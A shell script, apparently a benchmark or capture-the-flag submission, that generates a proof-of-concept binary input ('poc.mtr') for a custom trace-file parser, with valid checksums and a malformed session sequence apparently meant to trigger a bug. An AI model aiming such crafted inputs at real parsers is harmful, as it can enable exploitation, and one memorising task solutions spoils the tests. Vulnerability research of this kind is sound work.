#!/bin/bash
set -e

mkdir -p /app/submission

python3 - <<'PYTHON'
from pathlib import Path
import binascii
import struct


MAGIC = b"MTRACE1\x00"
HEADER_SIZE = 24


def record(
    record_type: int,
    session_id: int,
    payload: bytes,
    sequence: int,
    key: int,
) -> bytes:
    encoded_session = session_id ^ ((key + sequence * 19) & 0xFFFF)
    encoded_payload = bytes(
        value ^ (
            (key + record_type + sequence * 11 + index * 7) & 0xFF
        )
        for index, value in enumerate(payload)
    )
    checksum_input = struct.pack(
        ">BBHH", record_type, 0, sequence, session_id
    ) + payload
    checksum = binascii.crc32(checksum_input)
    return (
        struct.pack(
            ">HBBHH",
            len(payload),
            record_type,
            0,
            sequence,
            encoded_session,
        )
        + encoded_payload
        + struct.pack(">I", checksum)
    )


def build(records: list[tuple[int, int, bytes]], key: int) -> bytes:
    encoded_records = b"".join(
        record(*item, sequence, key)
        for sequence, item in enumerate(records)
    )
    header = struct.pack(
        ">8sHHHHIHH",
        MAGIC,
        1,
        0,
        4,
        len(records),
        HEADER_SIZE,
        key,
        0,
    )
    body = header + encoded_records
    return body + struct.pack(">I", binascii.crc32(body))


poc = build(
    [
        (0x10, 0, struct.pack(">H", 16)),
        (0x20, 0, struct.pack(">H", 0)),
        (0x30, 1, struct.pack(">H", 0)),
        (0x40, 0, b""),
        (0x40, 1, b""),
        (0xFF, 0, b""),
    ],
    key=0x5E37,
)

Path("/app/submission/poc.mtr").write_bytes(poc)
PYTHON
